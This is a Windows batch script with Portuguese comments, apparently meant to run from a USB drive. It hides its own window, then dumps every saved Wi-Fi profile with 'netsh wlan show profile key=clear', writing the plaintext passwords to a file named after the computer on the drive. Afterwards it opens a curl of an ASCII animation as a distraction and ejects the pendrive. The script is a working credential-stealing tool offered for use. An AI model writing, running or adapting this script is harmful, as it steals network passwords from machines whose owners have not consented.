
@echo off
rem -- minimizar a janela --
if not "%1"=="min" start "" /min "%~f0" min & exit

setlocal enabledelayedexpansion

rem -- identifica o notebook e define o arquivo --
set "self=%~dp0%COMPUTERNAME%_conectado.txt"

rem -- cabeçalho do relatório --
echo ===== xWi-Fi (%date% %time%) =====>>"%self%"
echo Notebook: %COMPUTERNAME%>>"%self%"
echo.>>"%self%"

rem -- coleta os perfis Wi-Fi --
for /f "usebackq delims=" %%P in (`powershell -NoProfile -Command "(netsh wlan show profiles) -match ':' | ForEach-Object { ($_.Split(':',2)[1].Trim()) }"`) do (
    echo [%%P]>>"%self%"
    netsh wlan show profile name="%%~P" key=clear >>"%self%" 2>&1
    echo.>>"%self%"
)

start cmd /k "curl ascii.live/nyan"

echo.

REM ejetar pendrive.

echo Ejetando o pendrive...
echo select volume D > %temp%\eject.txt
echo remove letter=D >> %temp%\eject.txt
diskpart /s %temp%\eject.txt

Excluir o arquivo temporário
del %temp%\eject.txt

endlocal
exit
